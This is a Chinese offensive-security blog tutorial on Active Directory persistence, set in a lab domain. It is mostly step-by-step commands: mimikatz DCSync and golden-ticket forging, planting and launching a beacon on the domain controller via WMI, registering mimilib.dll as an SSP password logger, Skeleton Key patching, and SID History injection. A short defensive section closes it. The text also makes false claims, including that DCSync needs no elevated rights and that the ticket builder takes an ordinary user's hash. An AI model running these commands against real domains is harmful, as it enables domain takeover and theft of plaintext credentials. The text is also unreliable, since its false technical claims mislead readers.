原文地址：http://mp.weixin.qq.com/s?__biz=Mzg5NDgzNjU4Mw==&mid=2247491225&idx=1&sn=1c1f7549530a5f71dfa4f4fcebea993b&chksm=c018d491f76f5d8748ea82992d5b1fad98c661a0bd18509b3f199049da9bf1261ed304450cbf

# 20 内网渗透·域内权限维持：黄金票据、SSP、万能密码与 SID History

公众号：菜鸟学安全 | 作者：炫彩之星 | 发布时间：2026-12-07 08:30

![封面图](20_内网渗透·域内权限维持：黄金票据、SSP、万能密码与_SID_History_img_01.jpg)


前面讲了 Windows 和 Linux 上的权限维持，这期轮到域。域里的维持跟单机不是一回事——单机留个后门，管理员改密码、重装系统就没了；域里追求的是「就算域管把密码全改了，我还能进来」。这才是后渗透阶段最值钱的能力。

这篇讲四种手法：**黄金票据**用 krbtgt 的 Hash 伪造 TGT，一张票通吃全域所有服务；**SSP** 把抓明文密码的 dll 塞进 lsass，重启也生效；**Skeleton Key** 给所有账号挂一个万能密码，不用重启就生效，但重启后失效；**SID History** 给普通账号注入管理员的 SID，最隐蔽。

四种的门槛和特性差别很大，后面每一节都标清楚了。前提是老规矩：要有域内凭据，多数操作需要域控权限或管理员权限。

## 一、黄金票据：伪造 TGT，通吃全域

黄金票据伪造的是 TGT。因为整个域的票据都由 krbtgt 这一把钥匙签发，拿到它的 Hash，就能造出任意用户、任意权限的票——**影响的是域上所有服务**。

**制作金票的四个条件：**

1. 域名

2. 域的 SID 值

3. krbtgt 账号的密码 Hash

4. 伪造的用户名（可以是任意名字）

**第一步：收集前三样。** 普通域用户权限就能做：

```
shell whoami
shell whoami /all
```

![whoami 获取域名](20_内网渗透·域内权限维持：黄金票据、SSP、万能密码与_SID_History_img_02.png)

![whoami /all 获取域 SID](20_内网渗透·域内权限维持：黄金票据、SSP、万能密码与_SID_History_img_03.png)

**第二步：拿 krbtgt 的 Hash。**

```
mimikatz lsadump::dcsync /user:krbtgt@god.org
```

![dcsync 拉取 krbtgt Hash](20_内网渗透·域内权限维持：黄金票据、SSP、万能密码与_SID_History_img_04.png)

![dcsync 执行结果](20_内网渗透·域内权限维持：黄金票据、SSP、万能密码与_SID_History_img_05.png)

关键在这行：

```
Hash NTLM: 58e91a5ac358d86513ab224312314061
```

值得说一句：这条命令**只要是域内用户就能执行**，不需要管理员权限——凭这个 Hash 造出票据，就等于拿到了域控权限，进而拿到整个域。

**第三步：用 CS 内置模块伪造。** 设置伪造的用户名、域名、域 SID、域内普通用户的 Hash，然后 Build：

![CS 的 Golden Ticket 模块](20_内网渗透·域内权限维持：黄金票据、SSP、万能密码与_SID_History_img_06.png)

![填写伪造参数](20_内网渗透·域内权限维持：黄金票据、SSP、万能密码与_SID_History_img_07.png)

![Build 生成票据](20_内网渗透·域内权限维持：黄金票据、SSP、万能密码与_SID_History_img_08.png)

Build 之后票据就生成好了：

![伪造成功](20_内网渗透·域内权限维持：黄金票据、SSP、万能密码与_SID_History_img_09.png)

也可以用 mimikatz 直接看当前票据：

```
kerberos::list
```

![kerberos::list 查看票据](20_内网渗透·域内权限维持：黄金票据、SSP、万能密码与_SID_History_img_10.png)

mimikatz 伪造的票据是注入内存的，后面要配合 `ptt`（pass-the-ticket）使用。

**第四步：清理旧票据再注入。** 不清干净容易和旧票冲突：

```
klist purge
kerberos::purge
```

**第五步：验证票据。** 有了票，可以直接访问域控的 C 盘（前提是已经建立 IPC 连接）：

```
shell dir \\owa.god.org\c$
```

![通过票据访问域控 C 盘](20_内网渗透·域内权限维持：黄金票据、SSP、万能密码与_SID_History_img_11.png)

访问成功，说明票据生效了。

动手之前先确认 4444 端口没被占用：

```
netstat -ano | findstr 4444
```

![查看 4444 端口占用情况](20_内网渗透·域内权限维持：黄金票据、SSP、万能密码与_SID_History_img_12.png)

**第六步：把后门丢进域控并执行。** 先在 kali 上生成一个程序，上传到已拿下的机器：

```
upload /home/zhian/redteamtools/beacon.exe C:\Users\Administrator\Desktop\beacon.exe
```

![上传 beacon 到普通域用户机器](20_内网渗透·域内权限维持：黄金票据、SSP、万能密码与_SID_History_img_13.png)

再借票据把它复制到域控的 C 盘：

```
shell copy C:\Users\Administrator\Desktop\beacon.exe \\192.168.52.138\c$
```

![复制到域控 C 盘](20_内网渗透·域内权限维持：黄金票据、SSP、万能密码与_SID_History_img_14.png)

确认文件到位：

```
shell dir \\owa.god.org\c$
```

![域控 C 盘上已有 beacon.exe](20_内网渗透·域内权限维持：黄金票据、SSP、万能密码与_SID_History_img_15.png)

用 WMI 远程启动它（走 Kerberos 认证，正好用上刚伪造的票）：

```
shell wmic /authority:"Kerberos:god.org\owa" /node:"owa" process call create "cmd /c c:\beacon.exe"
```

![WMI 远程执行 beacon](20_内网渗透·域内权限维持：黄金票据、SSP、万能密码与_SID_History_img_16.png)

执行成功。回到域控上看进程和端口——beacon 会在 4444 上监听：

```
netstat -ano | findstr 4444
```

![域控上 4444 端口在监听](20_内网渗透·域内权限维持：黄金票据、SSP、万能密码与_SID_History_img_17.png)

端口确实起来了。这时用 CS 的 `connect` 连上域控 IP，就能拿到域控的管理员权限：

```
connect 192.168.52.138
```

进去执行 `shell whoami`，可以看到已经是域控的管理员权限：

![域控会话 whoami](20_内网渗透·域内权限维持：黄金票据、SSP、万能密码与_SID_History_img_18.png)

**说句实话**：这一步我这次实验没成功，怀疑是靶机的问题——上次点后门也没反弹回 shell。但从结果看，进程确实起来了、脚本也执行了，换到正常的域环境里应该能通。大家打横向移动时可以用这种「票据 + WMI」的组合去访问域控，核心就是票据伪造这条路。

## 二、SSP：把抓密码的 dll 塞进 lsass

SSP 是用于身份验证的 dll。系统启动时会把它加载进 `lsass.exe` 进程；而 LSA 是可扩展的，所以我们可以放一个自定义 dll 进去——这个 dll 的作用只有一个：**记录所有登录到本机的明文账号密码**。

用的是 mimikatz 自带的 `mimilib.dll`。前提是位数要对上（32 位系统配 32 位 dll）。

**第一步：投递 dll。** 先传到桌面，再复制进 System32——直接从 kali 上传到 System32 往往因为权限失败：

```
upload /home/zhian/mimilib.dll C:\Users\Administrator\Desktop\
```

```
copy C:\Users\Administrator\Desktop\mimilib.dll C:\Windows\System32
```

![上传 mimilib.dll](20_内网渗透·域内权限维持：黄金票据、SSP、万能密码与_SID_History_img_19.png)

![复制到 System32](20_内网渗透·域内权限维持：黄金票据、SSP、万能密码与_SID_History_img_20.png)

![复制成功（提示是否覆盖）](20_内网渗透·域内权限维持：黄金票据、SSP、万能密码与_SID_History_img_21.png)

**第二步：注册到 Security Packages。** 先看当前值：

```
shell reg query hklm\system\currentcontrolset\control\lsa\ /v "Security Packages"
```

![查看当前 Security Packages](20_内网渗透·域内权限维持：黄金票据、SSP、万能密码与_SID_History_img_22.png)

然后把 mimilib 追加进去。注意这条要在 **PowerShell** 里执行，cmd 下会报错：

```
reg add hklm\system\currentcontrolset\control\lsa\ /v "Security Packages" /d "kerberos\0msv1_0\0schannel\0wdigest\0tspkg\0pku2u\0mimilib" /t REG_MULTI_SZ
```

![写入 Security Packages](20_内网渗透·域内权限维持：黄金票据、SSP、万能密码与_SID_History_img_23.png)

`\0` 是 REG_MULTI_SZ 的分隔符，别漏。

**第三步：重启看效果。** 重启后只要有用户成功登录，`C:\Windows\System32` 下就会生成 `kiwisso.log`，里面记着登录账号和明文密码：

![生成 kiwisso.log](20_内网渗透·域内权限维持：黄金票据、SSP、万能密码与_SID_History_img_24.png)

![日志里的登录账号与密码](20_内网渗透·域内权限维持：黄金票据、SSP、万能密码与_SID_History_img_25.png)

这条路的优势是**重启也不失效**，只要注册表项还在，就一直抓。

**第二种：memssp，不落 dll。** 用 mimikatz 直接注入，效果一样：

```
privilege::debug
misc::memssp
```

```
type C:\Windows\System32\mimilsa.log
```

![memssp 注入成功](20_内网渗透·域内权限维持：黄金票据、SSP、万能密码与_SID_History_img_26.png)

![mimilsa.log 中的记录](20_内网渗透·域内权限维持：黄金票据、SSP、万能密码与_SID_History_img_27.png)

实测有效，之后每次登录都会被记进去。

## 三、Skeleton Key：一个万能密码

Skeleton Key 是一种不用重启域控就能生效的手法。它装在 64 位域控上，支持 Windows Server 2003 到 2012 R2，效果是：**所有域用户都能用一个万能密码登录，同时原来的密码照样能用**。

实现上是在域控的 lsass 里打补丁：

```
privilege::debug
misc::skeleton
```

之后默认的万能密码就是 `mimikatz`。拿它去连域控：

```
net use \\owa.god.org mimikatz /user:administrator@god.org
net use
```

三个限制必须记住：

• 它只是给所有账户额外加了一个密码，**改不了权限**——你仍然只是那个账号本身的权限

• **重启后失效**，属于内存级手法

• 只支持到 2012 R2，更高版本（2016 起）不再有效

## 四、SID History：给普通账号注入管理员身份

SID History 本来是域迁移时要用的属性——迁移用户时把旧 SID 记在新账号上，保证旧资源的 ACL 还能生效。这个「历史身份也会被认可」的特性，正好可以拿来做后门。

![SID History 属性](20_内网渗透·域内权限维持：黄金票据、SSP、万能密码与_SID_History_img_28.png)

**第一步：用 mimikatz 打补丁并写入 SID History。** 目标是把 administrator 的 SID 塞进普通用户 ming 的 SID History：

```
privilege::debug
sid::patch
sid::add /sam:ming /new:administrator
```

![sid::add 写入 SID History](20_内网渗透·域内权限维持：黄金票据、SSP、万能密码与_SID_History_img_29.png)

**第二步：验证写入结果。**

```
Import-Module ActiveDirectory
Get-ADUser ming -Properties sidhistory
```

![查看 ming 的 SID History](20_内网渗透·域内权限维持：黄金票据、SSP、万能密码与_SID_History_img_30.png)

**第三步：用 ming 登录验证。** 在 ming 用户的会话里执行：

```
whoami
dir \\owa.god.org\c$
```

![ming 用户访问域控 C 盘](20_内网渗透·域内权限维持：黄金票据、SSP、万能密码与_SID_History_img_31.png)

普通账号却能访问域控的 C 盘——SID History 生效了。

这条手法最隐蔽的地方在于：**账号列表、组成员、权限设置全都正常**，只有拉开 SID History 属性才看得到异常。而且它不依赖票据、不依赖内存补丁，写进 AD 数据库后就一直在。

## 写在最后

四种手法放在一起对比，差别其实很清楚：

| 手法 | 依赖什么 | 是否重启失效 | 隐蔽性 |
| --- | --- | --- | --- |
| 黄金票据 | krbtgt 的 Hash | 不改密码就一直有效 | 中（会留票据日志） |
| SSP | 一个 dll + 注册表项 | **不失效**，重启反而生效 | 中（dll 和 log 可查） |
| Skeleton Key | lsass 内存补丁 | **重启即失效** | 高（无文件落地） |
| SID History | 直接改 AD 属性 | 不失效 | **最高**（只有属性里可见） |

四种的共同点，还是那个老问题——**它们利用的都是「信任」**：信任票据自证、信任 LSA 的扩展点、信任 SID History 是合法迁移留下的。协议本身没坏，是这些信任被拿来当成了后门。

所以防守也就两条线：一是**管理好密钥**——krbtgt 定期轮换（怀疑泄露就连改两次，现存金票全部失效）、域管账号最小化使用；二是**盯住异常**——监控 `Security Packages` 注册表项变化、盯 `mimilib.dll` / `kiwisso.log` / `mimilsa.log` 这些特征文件、定期审计 SID History 非空的账号、检测 DCSync 行为。这几处守住任意一条，四种手法至少断一半。

域内权限维持的应用面很广，不管是日常项目还是红蓝对抗都绕不开它。学好这块，能省下大量重复渗透的时间。
